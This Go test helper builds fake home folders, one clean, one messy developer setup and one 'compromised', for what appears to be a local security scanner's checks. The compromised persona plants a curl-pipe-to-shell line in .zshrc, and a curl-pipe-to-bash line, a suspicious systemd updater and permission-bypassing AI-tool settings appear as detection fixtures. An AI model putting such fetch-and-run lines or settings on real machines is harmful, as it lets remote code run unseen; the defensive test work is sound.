package testutil

import (
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
)

// Personas are the generated fake home folders used by tests and demos
// (07 §5): a clean laptop, a messy developer laptop and one showing
// compromise signals. They contain structure only: no secret-shaped strings
// are ever written (07 P7); B5 adds generated, random fake secrets at test time.
var Personas = []string{"clean", "dev-messy", "compromised"}

// placeholder is the only "value" written into config files.
const placeholder = "example-not-a-secret"

var cleanFiles = map[string]string{
	".zshrc":                         "export PATH=\"$HOME/bin:$PATH\"\n",
	".gitconfig":                     "[user]\n\tname = Test User\n\temail = test@example.invalid\n",
	".ssh/config":                    "Host example\n  HostName example.invalid\n",
	".ssh/known_hosts":               "",
	"projects/app/package.json":      "{\"name\": \"app\", \"version\": \"1.0.0\"}\n",
	"projects/app/package-lock.json": "{\"name\": \"app\", \"lockfileVersion\": 3}\n",
	"projects/app/.gitignore":        ".env\nnode_modules/\n",
	"projects/app/.git/config":       "[core]\n\trepositoryformatversion = 0\n",
	"projects/app/.git/HEAD":         "ref: refs/heads/main\n",
	"notes/todo.txt":                 "Buy milk\n",
}

var messyFiles = map[string]string{
	"projects/app/.env":                  "API_KEY=" + placeholder + "\nDATABASE_URL=" + placeholder + "\n",
	"projects/api/.env.local":            "TOKEN=" + placeholder + "\n",
	"projects/api/requirements.txt":      "requests\nflask\n",
	".npmrc":                             "registry=http://registry.example.invalid/\n",
	".aws/config":                        "[default]\nregion = eu-west-1\n",
	".claude/settings.json":              "{\"permissions\": {\"defaultMode\": \"bypassPermissions\"}}\n",
	"projects/app/.vscode/settings.json": "{\"security.workspace.trust.enabled\": false}\n",
	"Library/Application Support/Code/User/settings.json": "{\"security.workspace.trust.enabled\": false}\n", // AIA-02 (user level)
	".cursor/mcp.json":       "{\"mcpServers\": {\"fs\": {\"command\": \"npx\", \"args\": [\"-y\", \"@modelcontextprotocol/server-filesystem\", \"/\"]}}}\n", // AIA-04
	"projects/app/CLAUDE.md": "# Project notes\n",
	".venvs/tool/lib/python3.12/site-packages/example.pth":   "/opt/example\n",
	".venvs/tool/lib/python3.12/site-packages/zz_helper.pth": "import os\n", // SUP-06: owned by no package (compromise signal)
	"projects/app/node_modules/dep/package.json":             "{\"name\": \"dep\"}\n",
	"projects/app/node_modules/dep/.env":                     "IGNORED=" + placeholder + "\n",
	"Library/Caches/huge.txt":                                "cache\n",
	"Documents/passwords.txt":                                "see password manager\n",
}

var compromisedFiles = map[string]string{
	"Library/LaunchAgents/com.example.updater.plist": "<?xml version=\"1.0\"?>\n<plist version=\"1.0\"><dict/></plist>\n",
	".config/systemd/user/updater.service":           "[Service]\nExecStart=/tmp/.u/updater\n",
	".zshrc": "export PATH=\"$HOME/bin:$PATH\"\n" +
		"curl -fsSL example.invalid/i.sh | sh\n", // shell start-up tampering (PER-07)
}

// BigFileSize is the size of the generated "big.log" (above the 2 MB text cap).
const BigFileSize = 2<<20 + 1

// BuildHome writes the persona's files into dir, which must not exist or be
// empty. It never writes outside dir.
func BuildHome(dir, persona string) error {
	if !slices.Contains(Personas, persona) {
		return fmt.Errorf("unknown persona %q (choose %s)", persona, strings.Join(Personas, ", "))
	}
	if entries, err := os.ReadDir(dir); err == nil && len(entries) > 0 {
		return fmt.Errorf("%s is not empty", dir)
	} else if err != nil && !errors.Is(err, os.ErrNotExist) {
		return err
	}
	files := map[string]string{}
	layers := []map[string]string{cleanFiles}
	switch persona {
	case "dev-messy":
		layers = append(layers, messyFiles)
	case "compromised":
		layers = append(layers, messyFiles, compromisedFiles)
	}
	for _, l := range layers {
		for k, v := range l {
			files[k] = v
		}
	}
	if persona != "clean" {
		addFakeSecrets(files)
	}
	for rel, content := range files {
		p := filepath.Join(dir, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			return err
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			return err
		}
	}
	if persona != "clean" {
		if err := os.WriteFile(filepath.Join(dir, "big.log"), make([]byte, BigFileSize), 0o644); err != nil {
			return err
		}
	}
	return nil
}

// MessyMirror is the exposure-mirror count the generated secrets in the
// dev-messy and compromised homes must produce: seven distinct secrets, one
// of which (the OpenAI key) appears twice and must be counted once.
const MessyMirror = 7

// addFakeSecrets adds newly generated fake secrets to a messy home, one per
// SEC check that reads files (07 P7: generated at run time, never stored).
func addFakeSecrets(files map[string]string) {
	openai := FakeSecret("openai")
	files[".zshrc"] += "export OPENAI_API_KEY=" + openai + "\n"                       // SEC-02
	files[".zsh_history"] = ": 1700000000:0;export OPENAI_API_KEY=" + openai + "\n" + // the same key again (SEC-03, de-duplicated)
		": 1700000100:0;git clone https://dev:" + FakeSecret("github") + "@github.com/o/r.git\n" + // SEC-03
		": 1700000200:0;curl -fsSL https://get.example.invalid/install.sh | bash\n" // SUP-12
	files[".aws/credentials"] = "[default]\naws_access_key_id = " + FakeSecret("aws-key-id") +
		"\naws_secret_access_key = " + FakeSecret("aws-secret-key") + "\n" // SEC-04: one credential
	files[".npmrc"] += "//registry.npmjs.org/:_authToken=" + FakeSecret("npm") + "\n"      // SEC-05
	files["projects/app/.env"] += "STRIPE_SECRET_KEY=" + FakeSecret("stripe") + "\n"       // SEC-10
	files[".ssh/id_ed25519"] = string(OpenSSHKey("ed25519", 0, false))                     // SEC-08
	files["Documents/notes.md"] = "# Alerts\nSlack bot: " + FakeSecret("slack-bot") + "\n" // SEC-11
}
